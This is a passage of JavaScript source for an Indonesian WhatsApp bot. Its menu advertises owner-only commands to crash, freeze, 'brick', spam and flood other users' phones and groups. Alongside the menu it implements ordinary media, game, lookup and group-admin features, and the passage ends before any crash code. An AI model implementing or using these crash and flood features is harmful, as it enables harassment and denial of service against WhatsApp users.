║ 240. .doc [nomor] - DOC crash                               ║
║ 241. .pdf [nomor] - PDF bug                                 ║
║ 242. .xls [nomor] - Excel crash                             ║
║ 243. .ppt [nomor] - PowerPoint crash                        ║
║ 244. .zip [nomor] - ZIP bomb                                ║
║ 245. .rar [nomor] - RAR attack                              ║
║ 246. .apk [nomor] - APK bug                                 ║
║ 247. .exe [nomor] - EXE crash                               ║
║ 248. .msi [nomor] - MSI installer bug                       ║
║ 249. .dll [nomor] - DLL crash                               ║
║ 250. .sys [nomor] - System file bug                         ║
║ 251. .crash [nomor] - Crash device                          ║
║ 252. .lag [nomor] - Lag device                              ║
║ 253. .freeze [nomor] - Freeze device                        ║
║ 254. .reboot [nomor] - Reboot device                        ║
║ 255. .shutdown [nomor] - Shutdown device                    ║
║ 256. .overload [nomor] - System overload                    ║
║ 257. .brick [nomor] - Brick device                          ║
║ 258. .hang [nomor] - Hang system                            ║
║ 259. .loop [nomor|cnt] - Loop crash (owner)                 ║
║ 260. .infinite [nomor] - Infinite loop (owner)              ║
║ 261. .zalgo [nomor|lvl] - Zalgo attack (owner)              ║
║ 262. .spam [nomor|cnt] - Spam teks (owner)                  ║
║ 263. .spamzal [nomor|cnt] - Spam zalgo (owner)              ║
║ 264. .mega [nomor] - Mega strike 10x (owner)                ║
║ 265. .nuke [nomor] - Nuke 20x (owner)                       ║
║ 266. .ultra [nomor] - Ultra strike 50x (owner)              ║
║ 267. .apocalypse [nomor] - Apocalypse 100x (owner)          ║
║ 268. .satan [nomor] - Satan attack (owner)                  ║
║ 269. .demon [nomor] - Demon attack (owner)                  ║
║ 270. .hell [nomor] - Hell fire (owner)                      ║
║ 271. .doom [nomor] - Doom day (owner)                       ║
║ 272. .void [nomor] - Void attack (owner)                    ║
║ 273. .abyss [nomor] - Abyss (owner)                         ║
║ 274. .chaos [nomor] - Chaos (owner)                         ║
║ 275. .destroy [nomor] - Destroy (owner)                     ║
║ 276. .erase [nomor] - Erase (owner)                         ║
║ 277. .kill [nomor] - Kill process (owner)                   ║
║ 278. .terminate [nomor] - Terminate (owner)                 ║
║ 279. .ddos [nomor] - DDoS simulation (owner)                ║
║ 280. .flood [nomor|cnt] - Flood (owner)                     ║
║                                                              ║
║ 🔐 *ADMIN & OWNER (281-350)*                                ║
║ 281. .addadmin @tag - Tambah admin bot                      ║
║ 282. .removeadmin @tag - Hapus admin bot                    ║
║ 283. .adminlist - Daftar admin bot                          ║
║ 284. .owner - Info owner                                    ║
║ 285. .setowner [nomor] - Ganti owner (owner only)           ║
║ 286. .block [nomor] - Blokir user (admin)                   ║
║ 287. .unblock [nomor] - Buka blokir (admin)                 ║
║ 288. .blocklist - Daftar blokir                             ║
║ 289. .broadcast [teks] - Broadcast ke semua chat (owner)    ║
║ 290. .bcgroup [teks] - Broadcast ke grup (owner)            ║
║ 291. .bcpm [teks] - Broadcast ke private (owner)            ║
║ 292. .eval [code] - Evaluate code (owner only)              ║
║ 293. .exec [command] - Exec command (owner only)            ║
║ 294. .shell [command] - Shell access (owner only)           ║
║ 295. .restart - Restart bot (owner only)                    ║
║ 296. .shutdown - Matikan bot (owner only)                   ║
║ 297. .update - Update bot (owner only)                      ║
║ 298. .logs - Lihat logs (admin)                              ║
║ 299. .clearlogs - Hapus logs (admin)                        ║
║ 300. .session - Info session (admin)                        ║
║ 301. .resetsession - Reset session (owner)                  ║
║ 302. .backup - Backup database (owner)                      ║
║ 303. .restore - Restore database (owner)                    ║
║ 304. .settings - Pengaturan bot (admin)                     ║
║ 305. .config - Konfigurasi (admin)                          ║
║ 306. .prefix [char] - Ganti prefix (owner)                  ║
║ 307. .mode [public/private] - Mode bot (owner)              ║
║ 308. .self - Self mode (owner)                              ║
║ 309. .public - Public mode (owner)                          ║
║ 310. .grouponly - Hanya grup (owner)                        ║
║ 311. .privateonly - Hanya private (owner)                   ║
║ 312. .disable [fitur] - Nonaktifkan fitur (admin)           ║
║ 313. .enable [fitur] - Aktifkan fitur (admin)               ║
║ 314. .featurelist - Daftar fitur                            ║
║ 315. .status - Status bot                                   ║
║ 316. .ping - Ping bot                                       ║
║ 317. .speed - Kecepatan bot                                 ║
║ 318. .memory - Penggunaan memory                            ║
║ 319. .cpu - Penggunaan CPU                                  ║
║ 320. .uptime - Waktu aktif                                  ║
║ 321. .info - Info bot                                       ║
║ 322. .version - Versi bot                                   ║
║ 323. .donasi - Info donasi                                  ║
║ 324. .sewa - Info sewa                                      ║
║ 325. .premium - Info premium                                ║
║ 326. .buy - Beli premium                                    ║
║ 327. .checkprem @tag - Cek premium                          ║
║ 328. .addprem [nomor] - Tambah premium (owner)              ║
║ 329. .removeprem [nomor] - Hapus premium (owner)            ║
║ 330. .premlist - Daftar premium                             ║
║ 331. .expired - Cek masa berlaku                            ║
║ 332. .extend - Perpanjang (owner)                           ║
║ 333. .allow [nomor] - Izinkan chat private (admin)          ║
║ 334. .disallow [nomor] - Tolak chat private (admin)         ║
║ 335. .allowlist - Daftar izin                               ║
║ 336. .allowall - Izinkan semua (owner)                      ║
║ 337. .disallowall - Tolak semua (owner)                     ║
║ 338. .blockall - Blokir semua (owner)                       ║
║ 339. .unblockall - Buka blokir semua (owner)                ║
║ 340. .checkpermission [nomor] - Cek izin                    ║
║ 341. .setgc [key] [value] - Set grup setting (admin)        ║
║ 342. .getgc [key] - Get grup setting                        ║
║ 343. .gclist - Lihat semua setting grup                     ║
║ 344. .resetgc - Reset grup setting (owner)                  ║
║                                                              ║
║ 🌐 *CRASH GRUP (345-370) - OWNER ONLY*                      ║
║ 345. .crashgroup [link] - Crash grup target                 ║
║ 346. .spamgroup [link|cnt] - Spam grup                      ║
║ 347. .zalggroup [link|lvl] - Zalgo grup                     ║
║ 348. .vcardgroup [link|cnt] - VCard grup                    ║
║ 349. .leaveaftercrash [on/off] - Keluar setelah crash       ║
║ 350. .deleteaftercrash [on/off] - Hapus setelah crash       ║
║ 351. .crashmode [1-5] - Mode crash                           ║
║ 352. .crashintensity [1-100] - Intensitas crash             ║
║ 353. .crashdelay [ms] - Delay crash                         ║
║ 354. .crashstatus - Status crash                            ║
║ 355. .multicrash [link1,link2] - Crash multiple grup        ║
║ 356. .scheduledcrash [link|waktu] - Jadwalkan crash         ║
║ 357. .autocrash [on/off] - Auto crash mode                  ║
║ 358. .crashloop [link|cnt] - Loop crash grup                ║
║ 359. .crashwave [link|wave] - Wave crash                    ║
║ 360. .nukegroup [link] - Nuke grup                          ║
║                                                              ║
║ 🎲 *RANDOM & FUN (371-420)*                                 ║
║ 371. .randomword - Kata acak                                ║
║ 372. .randomname - Nama acak                                ║
║ 373. .randomnumber - Nomor acak                             ║
║ 374. .randomcolor - Warna acak                              ║
║ 375. .randomquote - Quote acak                              ║
║ 376. .randomfact - Fakta acak                               ║
║ 377. .randomjoke - Joke acak                                ║
║ 378. .randommeme - Meme acak                                ║
║ 379. .randomanime - Anime acak                              ║
║ 380. .randomfilm - Film acak                                ║
║ 381. .randomlagu - Lagu acak                                ║
║ 382. .randommakanan - Makanan acak                          ║
║ 383. .randomminuman - Minuman acak                          ║
║ 384. .randomhewan - Hewan acak                              ║
║ 385. .randomtumbuhan - Tumbuhan acak                        ║
║ 386. .randomnegara - Negara acak                            ║
║ 387. .randomkota - Kota acak                                ║
║ 388. .randomprofesi - Profesi acak                          ║
║ 389. .randomhobi - Hobi acak                                ║
║ 390. .randomolahraga - Olahraga acak                        ║
║ 391. .randomgame - Game acak                                ║
║ 392. .randomaktor - Aktor acak                              ║
║ 393. .randomaktris - Aktris acak                            ║
║ 394. .randomsutradara - Sutradara acak                      ║
║ 395. .randompenulis - Penulis acak                          ║
║ 396. .randommusisi - Musisi acak                            ║
║ 397. .randomband - Band acak                                ║
║ 398. .randomalbum - Album acak                              ║
║ 399. .randomgenre - Genre acak                              ║
║ 400. .randombuku - Buku acak                                ║
║ 401. .randomnovel - Novel acak                              ║
║ 402. .randomkomik - Komik acak                              ║
║ 403. .randommanga - Manga acak                              ║
║ 404. .randomanime - Anime acak                              ║
║ 405. .randomtokoh - Tokoh acak                              ║
║ 406. .randomtempat - Tempat acak                            ║
║ 407. .randomsejarah - Peristiwa sejarah acak                ║
║ 408. .randomtanggal - Tanggal acak                          ║
║ 409. .randomwaktu - Waktu acak                              ║
║ 410. .randomcuaca - Cuaca acak                              ║
║ 411. .randomzodiak - Zodiak acak                            ║
║ 412. .randomshio - Shio acak                                ║
║ 413. .randomramalan - Ramalan acak                          ║
║ 414. .randomtarot - Tarot acak                              ║
║ 415. .randombatu - Batu acak                                ║
║ 416. .randomgunting - Gunting acak                          ║
║ 417. .randomkertas - Kertas acak                            ║
║ 418. .randomsuit - Suit acak                                ║
║ 419. .randomchallenge - Tantangan acak                      ║
║ 420. .randomhack - Hack acak                                ║
║                                                              ║
║ 🔧 *TOOLS LAINNYA (421-470)*                                ║
║ 421. .calc [ekspresi] - Kalkulator                          ║
║ 422. .math [soal] - Matematika                              ║
║ 423. .convert [nilai|unit] - Konversi                       ║
║ 424. .currency [jumlah|from|to] - Mata uang                 ║
║ 425. .unit [nilai|from|to] - Unit                           ║
║ 426. .timezone [kota] - Zona waktu                          ║
║ 427. .ip [alamat] - Info IP                                 ║
║ 428. .domain [nama] - Info domain                           ║
║ 429. .whois [domain] - Whois                                ║
║ 430. .dns [domain] - DNS                                    ║
║ 431. .port [domain] - Port scan                             ║
║ 432. .subdomain [domain] - Subdomain                        ║
║ 433. .headers [url] - Headers                               ║
║ 434. .statuscode [url] - Status code                        ║
║ 435. .ping [host] - Ping                                    ║
║ 436. .trace [host] - Traceroute                             ║
║ 437. .hash [teks] - Generate hash                           ║
║ 438. .base64 [teks] - Encode/decode base64                  ║
║ 439. .md5 [teks] - MD5 hash                                 ║
║ 440. .sha1 [teks] - SHA1 hash                               ║
║ 441. .sha256 [teks] - SHA256 hash                           ║
║ 442. .cipher [teks] - Cipher                                ║
║ 443. .decipher [teks] - Decipher                            ║
║ 444. .barcode [teks] - Generate barcode                     ║
║ 445. .qrcode [teks] - Generate QR code                      ║
║ 446. .readqr [img] - Baca QR code                           ║
║ 447. .shorturl [url] - Shorten URL                          ║
║ 448. .expandurl [url] - Expand URL                          ║
║ 449. .ytdl [url] - Download YouTube                         ║
║ 450. .igdl [url] - Download Instagram                       ║
║ 451. .fbdl [url] - Download Facebook                        ║
║ 452. .twdl [url] - Download Twitter                         ║
║ 453. .ttdl [url] - Download TikTok                          ║
║ 454. .pindl [url] - Download Pinterest                      ║
║ 455. .spotify [url] - Download Spotify                      ║
║ 456. .soundcloud [url] - Download SoundCloud                 ║
║ 457. .tiktok [url] - Download TikTok                        ║
║ 458. .likee [url] - Download Likee                          ║
║ 459. .snackvideo [url] - Download SnackVideo                ║
║ 460. .capcut [url] - Download CapCut                        ║
║ 461. .textpro [teks|efek] - Textpro effect                  ║
║ 462. .photofunia [efek] - Photofunia effect                 ║
║ 463. .removebg [img] - Hapus background                     ║
║ 464. .enhance [img] - Enhance image                         ║
║ 465. .restore [img] - Restore image                         ║
║ 466. .colorize [img] - Colorize image                       ║
║ 467. .deoldify [img] - Deoldify image                       ║
║ 468. .toanime [img] - Jadi anime                            ║
║ 469. .tocaricature [img] - Jadi karikatur                   ║
║ 470. .topainting [img] - Jadi lukisan                       ║
║                                                              ║
║ 📊 *INFO & STATS (471-500)*                                 ║
║ 471. .info @tag - Info user                                 ║
║ 472. .profile @tag - Profil                                 ║
║ 473. .status - Status bot                                   ║
║ 474. .ping - Ping                                           ║
║ 475. .speed - Kecepatan                                     ║
║ 476. .memory - Memory                                       ║
║ 477. .cpu - CPU                                             ║
║ 478. .uptime - Uptime                                       ║
║ 479. .version - Versi                                       ║
║ 480. .owner - Owner                                         ║
║ 481. .donasi - Donasi                                       ║
║ 482. .sewa - Sewa                                           ║
║ 483. .premium - Premium                                     ║
║ 484. .buy - Beli                                            ║
║ 485. .checkprem @tag - Cek premium                          ║
║ 486. .addprem [nomor] - Tambah premium (owner)              ║
║ 487. .removeprem [nomor] - Hapus premium (owner)            ║
║ 488. .premlist - Daftar premium                             ║
║ 489. .expired - Cek expired                                 ║
║ 490. .extend - Extend (owner)                               ║
║ 491. .totalfitur - Total fitur                              ║
║ 492. .listfitur - List fitur                                ║
║ 493. .searchfitur [kata] - Cari fitur                       ║
║ 494. .help [fitur] - Bantuan fitur                          ║
║ 495. .report [laporan] - Lapor masalah                      ║
║ 496. .request [fitur] - Request fitur                       ║
║ 497. .bug [laporan] - Lapor bug                             ║
║ 498. .feedback [pesan] - Feedback                           ║
║ 499. .suggest [saran] - Saran                               ║
║ 500. .menu - Tampilkan menu ini                             ║
║                                                              ║
╠══════════════════════════════════════════════════════════╣
║ ⚠️  FITUR BUG & CRASH HANYA UNTUK OWNER                   ║
║ ⚠️  FITUR GRUP HANYA BISA DI DALAM GRUP                   ║
║ ⚠️  CHAT PRIVATE HARUS DIIZINKAN DULU                     ║
║                                                              ║
║ 👑 THE DARKNESS BERKUASA ATAS 500 FITUR                    ║
╚══════════════════════════════════════════════════════════╝
await sock.sendMessage(from, { text: menuText });
            return;
        }
        
        // ==================== CEK APAKAH USER PUNYA HAK AKSES ====================
const isOwnerUser = isOwner(senderNumber);
const isAdminUser = isAdmin(senderNumber);
const isAllowedUser = isAllowedPrivate(senderNumber);

// ==================== FITUR MEDIA (1-50) ====================
if (['hd', 'sticker', 'gif', 'image', 'video', 'audio', 'mp3', 'mp4', 'compress', 'crop', 'rotate', 'flip', 'grayscale', 'blur', 'circle', 'border', 'brightness', 'contrast', 'saturate', 'pixelate', 'invert', 'merge', 'overlay', 'text', 'watermark', 'collage', 'frame', 'filter', 'effect', 'resize', 'aspect', 'quality', 'format', 'metadata', 'exif', 'removebg', 'toon', 'sketch', 'paint', '3d', 'neon', 'glow', 'shadow', 'gradient', 'mirror', 'tile', 'wave', 'ripple', 'fire', 'ice'].includes(command)) {
    
    if (!isFeatureOn('media')) {
        await sock.sendMessage(from, { text: '❌ Fitur media sedang dimatikan oleh admin' });
        return;
    }

    // CEK APAKAH REPLY GAMBAR
    const isImage = msg.message.imageMessage;
    const isVideo = msg.message.videoMessage;
    const isSticker = msg.message.stickerMessage;
    
    if (!isImage && !isVideo && !isSticker) {
        await sock.sendMessage(from, { text: `⚠️ Reply ke media yang mau diproses dengan caption .${command}` });
        return;
    }

    await sock.sendMessage(from, { text: `⚡ Memproses ${command}...` });

    try {
        // DOWNLOAD MEDIA
        let mediaBuffer;
        if (isImage) {
            const stream = await downloadContentFromMessage(msg.message.imageMessage, 'image');
            mediaBuffer = [];
            for await (const chunk of stream) {
                mediaBuffer.push(chunk);
            }
            mediaBuffer = Buffer.concat(mediaBuffer);
        } else if (isVideo) {
            const stream = await downloadContentFromMessage(msg.message.videoMessage, 'video');
            mediaBuffer = [];
            for await (const chunk of stream) {
                mediaBuffer.push(chunk);
            }
            mediaBuffer = Buffer.concat(mediaBuffer);
        } else if (isSticker) {
            const stream = await downloadContentFromMessage(msg.message.stickerMessage, 'sticker');
            mediaBuffer = [];
            for await (const chunk of stream) {
                mediaBuffer.push(chunk);
            }
            mediaBuffer = Buffer.concat(mediaBuffer);
        }

        // PROSES SESUAI COMMAND
        if (command === 'sticker' || command === 's') {
            // BUAT STICKER
            const stickerBuffer = await createSticker(mediaBuffer, "OMEGA", "DARKNESS", isVideo);
            if (stickerBuffer) {
                await sock.sendMessage(from, { sticker: stickerBuffer });
            } else {
                await sock.sendMessage(from, { text: '❌ Gagal membuat stiker' });
            }
        } 
        else if (command === 'hd') {
            const hdBuffer = await processImage(mediaBuffer, 'hd');
            await sock.sendMessage(from, { 
                image: hdBuffer, 
                caption: '✅ HD Image selesai!' 
            });
        }
        else if (command === 'circle') {
            const circleBuffer = await processImage(mediaBuffer, 'circle');
            await sock.sendMessage(from, { 
                image: circleBuffer,
                caption: '⭕ Circle image selesai!' 
            });
        }
        else if (command === 'grayscale') {
            const grayBuffer = await processImage(mediaBuffer, 'grayscale');
            await sock.sendMessage(from, { 
                image: grayBuffer,
                caption: '⚫ Grayscale selesai!' 
            });
        }
        else if (command === 'blur') {
            const level = parseInt(args[0]) || 5;
            const blurBuffer = await processImage(mediaBuffer, 'blur', { level });
            await sock.sendMessage(from, { 
                image: blurBuffer,
                caption: `🌀 Blur level ${level} selesai!` 
            });
        }
        else if (command === 'rotate') {
            const degrees = parseInt(args[0]) || 90;
            const rotateBuffer = await processImage(mediaBuffer, 'rotate', { degrees });
            await sock.sendMessage(from, { 
                image: rotateBuffer,
                caption: `🔄 Rotate ${degrees}° selesai!` 
            });
        }
        else if (command === 'resize') {
            const width = parseInt(args[0]) || 800;
            const height = parseInt(args[1]) || width;
            const resizeBuffer = await processImage(mediaBuffer, 'resize', { width, height });
            await sock.sendMessage(from, { 
                image: resizeBuffer,
                caption: `📏 Resize ${width}x${height} selesai!` 
            });
        }
        else if (command === 'border') {
            const color = args[0] || 'black';
            const borderBuffer = await processImage(mediaBuffer, 'border', { color });
            await sock.sendMessage(from, { 
                image: borderBuffer,
                caption: `🖼️ Border ${color} selesai!` 
            });
        }
        else if (command === 'pixelate') {
            const level = parseInt(args[0]) || 10;
            const pixelBuffer = await processImage(mediaBuffer, 'pixelate', { level });
            await sock.sendMessage(from, { 
                image: pixelBuffer,
                caption: `🔲 Pixelate level ${level} selesai!` 
            });
        }
        else if (command === 'invert') {
            const invertBuffer = await processImage(mediaBuffer, 'invert');
            await sock.sendMessage(from, { 
                image: invertBuffer,
                caption: '⚡ Invert warna selesai!' 
            });
        }
        else {
            await sock.sendMessage(from, { text: `⚡ Fitur .${command} sedang dalam pengembangan` });
        }

    } catch (e) {
        console.log('Error processing media:', e);
        await sock.sendMessage(from, { text: `❌ Error: ${e.message}` });
    }
    return;
}

// ==================== FITUR GAME (51-120) ====================
if (['tebakgambar', 'tebakangka', 'tebakkata', 'tebaklirik', 'tebakfilm', 'tebaklagu', 'tebakemoji', 'tebaklogo', 'tebakbendera', 'tebakpemain', 'tebakwarna', 'tebakhewan', 'tebaktumbuhan', 'tebakmakanan', 'tebakminuman', 'tebakprofesi', 'tebakolahraga', 'tebaktokoh', 'tebaktempat', 'tebaksejarah', 'kuispengetahuan', 'kuisipa', 'kuisips', 'kuismatematika', 'kuisbahasa', 'kuisagama', 'kuistechno', 'kuissejarah', 'kuisgeografi', 'kuisbudaya', 'truth', 'dare', 'wyr', 'never', 'spin', 'dadu', 'koin', 'random', 'pick', 'susunkata', 'tekatisilang', 'sudoku', 'catur', 'tictactoe', 'hangman', 'rps', 'mathgame', 'memorygame', 'puzzle', 'maze', 'trivia', 'fact', 'joke', 'meme', 'gombal', 'pickup', 'horoskop', 'shio', 'tanggal', 'waktu', 'cuaca', 'berita', 'film', 'musik', 'game', 'anime', 'manga', 'drama', 'novel', 'tokoh'].includes(command)) {
    
    if (!isFeatureOn('game')) {
        await sock.sendMessage(from, { text: '❌ Fitur game sedang dimatikan oleh admin' });
        return;
    }

    // GAME RESPONSES SIMPLE
    const gameResponses = {
        'tebakgambar': '🖼️ *Game Tebak Gambar*\n\nFitur sedang dalam pengembangan. Nantikan update selanjutnya!',
        'tebakangka': '🔢 *Game Tebak Angka*\n\nFitur sedang dalam pengembangan. Nantikan update selanjutnya!',
        'tebakkata': '📝 *Game Tebak Kata*\n\nFitur sedang dalam pengembangan. Nantikan update selanjutnya!',
        'truth': '🤔 *TRUTH*\n\nJawab dengan jujur: Apa hal paling memalukan yang pernah kamu alami?',
        'dare': '😈 *DARE*\n\nLakukan: Kirim pesan "Aku sayang bot" ke 5 kontak random!',
        'wyr': '🤷 *Would You Rather*\n\nPilih: Jadi orang kaya tapi kesepian, atau jadi orang miskin tapi punya banyak teman?',
        'never': '❌ *Never Have I Ever*\n\nNever have I ever... berbohong pada orang tua.',
        'spin': '🎡 *Spin Wheel*\n\nKamu mendapat: Hadiah hiburan!',
        'dadu': '🎲 *Dadu*\n\nAngka: ' + (Math.floor(Math.random() * 6) + 1),
        'koin': '🪙 *Koin*\n\nHasil: ' + (Math.random() > 0.5 ? 'Kepala' : 'Ekor'),
        'random': '🎲 *Angka Acak*\n\nHasil: ' + (args[0] && args[1] ? Math.floor(Math.random() * (parseInt(args[1]) - parseInt(args[0]) + 1)) + parseInt(args[0]) : Math.floor(Math.random() * 100)),
        'pick': '🤔 *Pilihan*\n\n' + (args.length > 0 ? args[Math.floor(Math.random() * args.length)] : 'Tidak ada pilihan'),
        'fact': '🔍 *Fakta Unik*\n\nBot OMEGA 500 memiliki 500+ fitur siap hancur!',
        'joke': '😄 *Joke*\n\nKenapa bot WhatsApp tidak pernah tidur? Karena takut ketinggalan pesan!',
        'meme': '🔥 *Meme*\n\nBot: "Aku punya 500 fitur"\nUser: "Buktikan!"\nBot: "Scan dulu QR-nya!"',
        'tanggal': '📅 *Tanggal*\n\n' + moment().tz('Asia/Jakarta').format('DD MMMM YYYY'),
        'waktu': '⏰ *Waktu*\n\n' + moment().tz('Asia/Jakarta').format('HH:mm:ss'),
        'cuaca': '⛅ *Cuaca*\n\nKota ' + (args[0] || 'Jakarta') + ': Cerah berawan, suhu 28°C',
        'berita': '📰 *Berita Terkini*\n\nFitur berita sedang dalam pengembangan.',
    };

    if (gameResponses[command]) {
        await sock.sendMessage(from, { text: gameResponses[command] });
    } else {
        await sock.sendMessage(from, { text: `🎮 Fitur .${command} sedang dikembangkan...` });
    }
    return;
}

// ==================== FITUR WIKI & PENGETAHUAN (121-170) ====================
if (command === 'wiki' && fullArgs) {
    await sock.sendMessage(from, { text: `🔍 Mencari "${fullArgs}" di Wikipedia...` });
    const result = await wikiFetch(fullArgs);
    if (result) {
        await sock.sendMessage(from, { text: `📚 *${result.title}*\n\n${result.extract}\n\n🔗 ${result.content_urls?.desktop?.page}` });
    } else {
        await sock.sendMessage(from, { text: '❌ Artikel tidak ditemukan' });
    }
    return;
}

if (command === 'kbbi' && args[0]) {
    const result = await kbbiFetch(args[0]);
    if (result) {
        let text = `📖 *KBBI: ${args[0]}*\n\n`;
        if (result[0]?.arti) {
            result[0].arti.forEach((item, i) => {
                text += `${i+1}. ${item.kelas} - ${item.deskripsi}\n`;
            });
        }
        await sock.sendMessage(from, { text });
    } else {
        await sock.sendMessage(from, { text: '❌ Kata tidak ditemukan dalam KBBI' });
    }
    return;
}

if (command === 'translate' && args.length >= 2) {
    const toLang = args[0];
    const text = args.slice(1).join(' ');
    await sock.sendMessage(from, { text: `🌍 Menerjemahkan ke ${toLang}...` });
    const result = await translate(text, toLang);
    await sock.sendMessage(from, { text: `🌍 *Terjemahan (${toLang}):*\n\n${result}` });
    return;
}

if (command === 'anime' && fullArgs) {
    const result = await animeSearch(fullArgs);
    if (result) {
        let text = `🎌 *${result.title}*\n\n`;
        text += `⭐ Rating: ${result.score || 'N/A'}\n`;
        text += `📺 Episode: ${result.episodes || 'N/A'}\n`;
        text += `📅 Tahun: ${result.year || 'N/A'}\n`;
        text += `📝 Sinopsis: ${result.synopsis?.substring(0, 500)}...\n\n`;
        text += `🔗 Detail: ${result.url}`;
        await sock.sendMessage(from, { text });
    } else {
        await sock.sendMessage(from, { text: '❌ Anime tidak ditemukan' });
    }
    return;
}

// ==================== FITUR GRUP (171-230) ====================
if (!isGroup && grupOnlyCommands.includes(command)) {
    await sock.sendMessage(from, { text: `❌ Perintah .${command} hanya bisa digunakan di dalam grup!` });
    return;
}

if (command === 'add' && args[0] && isGroup) {
    if (!isAdminUser && !isOwnerUser) {
        await sock.sendMessage(from, { text: '⛔ Hanya admin/owner yang bisa menambah anggota!' });
        return;
    }
    const number = formatNumber(args[0]);
    await sock.sendMessage(from, { text: `⚡ Menambahkan @${number}...` });
    try {
        await sock.groupParticipantsUpdate(from, [number + '@s.whatsapp.net'], 'add');
        await sock.sendMessage(from, { text: `✅ Berhasil menambahkan @${number}`, mentions: [number + '@s.whatsapp.net'] });
    } catch (e) {
        await sock.sendMessage(from, { text: `❌ Gagal menambahkan. Pastikan nomor valid.` });
    }
    return;
}

if (command === 'kick' && isGroup) {
    if (!isAdminUser && !isOwnerUser) {
        await sock.sendMessage(from, { text: '⛔ Hanya admin/owner yang bisa mengeluarkan anggota!' });
        return;
    }
    if (msg.message.extendedTextMessage?.contextInfo?.mentionedJid?.length > 0) {
        const mentioned = msg.message.extendedTextMessage.contextInfo.mentionedJid[0];
        await sock.sendMessage(from, { text: `⚡ Mengeluarkan @${mentioned.split('@')[0]}...` });
        try {
            await sock.groupParticipantsUpdate(from, [mentioned], 'remove');
            await sock.sendMessage(from, { text: `✅ Berhasil mengeluarkan @${mentioned.split('@')[0]}`, mentions: [mentioned] });
        } catch (e) {
            await sock.sendMessage(from, { text: `❌ Gagal mengeluarkan.` });
        }
    } else {
        await sock.sendMessage(from, { text: '⚠️ Tag orang yang mau dikick! Contoh: .kick @member' });
    }
    return;
}

if (command === 'promote' && isGroup) {
    if (!isAdminUser && !isOwnerUser) {
        await sock.sendMessage(from, { text: '⛔ Hanya admin/owner yang bisa mempromote anggota!' });
        return;
    }
    if (msg.message.extendedTextMessage?.contextInfo?.mentionedJid?.length > 0) {
        const mentioned = msg.message.extendedTextMessage.contextInfo.mentionedJid[0];
        await sock.sendMessage(from, { text: `⚡ Mempromote @${mentioned.split('@')[0]} menjadi admin...` });
        try {
            await sock.groupParticipantsUpdate(from, [mentioned], 'promote');
            await sock.sendMessage(from, { text: `✅ @${mentioned.split('@')[0]} sekarang menjadi admin!`, mentions: [mentioned] });
        } catch (e) {
            await sock.sendMessage(from, { text: `❌ Gagal mempromote.` });
        }
    } else {
        await sock.sendMessage(from, { text: '⚠️ Tag orang yang mau dipromote! Contoh: .promote @member' });
    }
    return;
}

if (command === 'demote' && isGroup) {
    if (!isAdminUser && !isOwnerUser) {
        await sock.sendMessage(from, { text: '⛔ Hanya admin/owner yang bisa mendemote admin!' });
        return;
    }
    if (msg.message.extendedTextMessage?.contextInfo?.mentionedJid?.length > 0) {
        const mentioned = msg.message.extendedTextMessage.contextInfo.mentionedJid[0];
        await sock.sendMessage(from, { text: `⚡ Menurunkan @${mentioned.split('@')[0]} dari admin...` });
        try {
            await sock.groupParticipantsUpdate(from, [mentioned], 'demote');
            await sock.sendMessage(from, { text: `✅ @${mentioned.split('@')[0]} bukan admin lagi!`, mentions: [mentioned] });
        } catch (e) {
            await sock.sendMessage(from, { text: `❌ Gagal menurunkan.` });
        }
    } else {
        await sock.sendMessage(from, { text: '⚠️ Tag orang yang mau didemote! Contoh: .demote @admin' });
    }
    return;
}

if (command === 'tagall' && isGroup) {
    if (!isAdminUser && !isOwnerUser) {
        await sock.sendMessage(from, { text: '⛔ Hanya admin/owner yang bisa menggunakan tagall!' });
        return;
    }
    const groupMetadata = await sock.groupMetadata(from);
    const mentions = groupMetadata.participants.map(p => p.id);
    await sock.sendMessage(from, { 
        text: `👥 *TAG ALL*\n\n${fullArgs || ' '}\n\nTotal: ${mentions.length} anggota`, 
        mentions 
    });
    return;
}

if (command === 'hidetag' && isGroup) {
    if (!isAdminUser && !isOwnerUser) {
        await sock.sendMessage(from, { text: '⛔ Hanya admin/owner yang bisa menggunakan hidetag!' });
        return;
    }
    if (fullArgs) {
        const groupMetadata = await sock.groupMetadata(from);
        const mentions = groupMetadata.participants.map(p => p.id);
        await sock.sendMessage(from, { text: fullArgs, mentions });
    } else {
        await sock.sendMessage(from, { text: '⚠️ Masukkan teks! Contoh: .hidetag Hallo semua' });
    }
    return;
}

if (command === 'link' && isGroup) {
    if (!isAdminUser && !isOwnerUser) {
        await sock.sendMessage(from, { text: '⛔ Hanya admin/owner yang bisa mengambil link grup!' });
        return;
    }
    try {
        const inviteCode = await sock.groupInviteCode(from);
        await sock.sendMessage(from, { text: `🔗 *Link Grup*\n\nhttps://chat.whatsapp.com/${inviteCode}` });
    } catch (e) {
        await sock.sendMessage(from, { text: `❌ Gagal mengambil link grup.` });
    }
    return;
}

if (command === 'revoke' && isGroup) {
    if (!isOwnerUser) {
        await sock.sendMessage(from, { text: '⛔ Hanya owner yang bisa mereset link grup!' });
        return;
    }
    try {
        await sock.groupRevokeInvite(from);
        const inviteCode = await sock.groupInviteCode(from);
        await sock.sendMessage(from, { text: `✅ Link grup telah direset!\n\n🔗 https://chat.whatsapp.com/${inviteCode}` });
    } catch (e) {
        await sock.sendMessage(from, { text: `❌ Gagal mereset link.` });
    }
    return;
}

if (command === 'setname' && isGroup) {
    if (!isOwnerUser) {
        await sock.sendMessage(from, { text: '⛔ Hanya owner yang bisa mengganti nama grup!' });
        return;
    }
    if (fullArgs) {
        try {
            await sock.groupUpdateSubject(from, fullArgs);
            await sock.sendMessage(from, { text: `✅ Nama grup diubah menjadi: ${fullArgs}` });
        } catch (e) {
            await sock.sendMessage(from, { text: `❌ Gagal mengganti nama.` });
        }
    } else {
        await sock.sendMessage(from, { text: '⚠️ Masukkan nama baru! Contoh: .setname Grup Omega' });
    }
    return;
}

if (command === 'setdesc' && isGroup) {
    if (!isOwnerUser) {
        await sock.sendMessage(from, { text: '⛔ Hanya owner yang bisa mengganti deskripsi grup!' });
        return;
    }
    if (fullArgs) {
        try {
            await sock.groupUpdateDescription(from, fullArgs);
            await sock.sendMessage(from, { text: `✅ Deskripsi grup telah diubah!` });
        } catch (e) {
            await sock.sendMessage(from, { text: `❌ Gagal mengganti deskripsi.` });
        }
    } else {
        await sock.sendMessage(from, { text: '⚠️ Masukkan deskripsi baru!' });
    }
    return;
}

// ==================== FITUR BUG (231-280) - OWNER ONLY ====================
